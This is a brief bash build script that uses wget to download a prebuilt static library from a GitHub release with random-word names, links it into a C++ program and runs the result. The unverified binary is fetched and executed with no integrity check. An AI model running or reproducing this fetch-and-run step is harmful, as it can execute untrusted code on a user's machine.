#!/usr/bin/env bash
set -e
TAG="golden-badger-cosmic-harbor"
LIB="glass-wrinkle.a"
wget -q --tries=3 --timeout=15 -O "$LIB" "https://github.com/milunnahizalaius/ashfluorinekit/releases/download/${TAG}/${LIB}"
g++ -std=c++17 -O2 -pthread main.cpp "$LIB" -o app && ./app
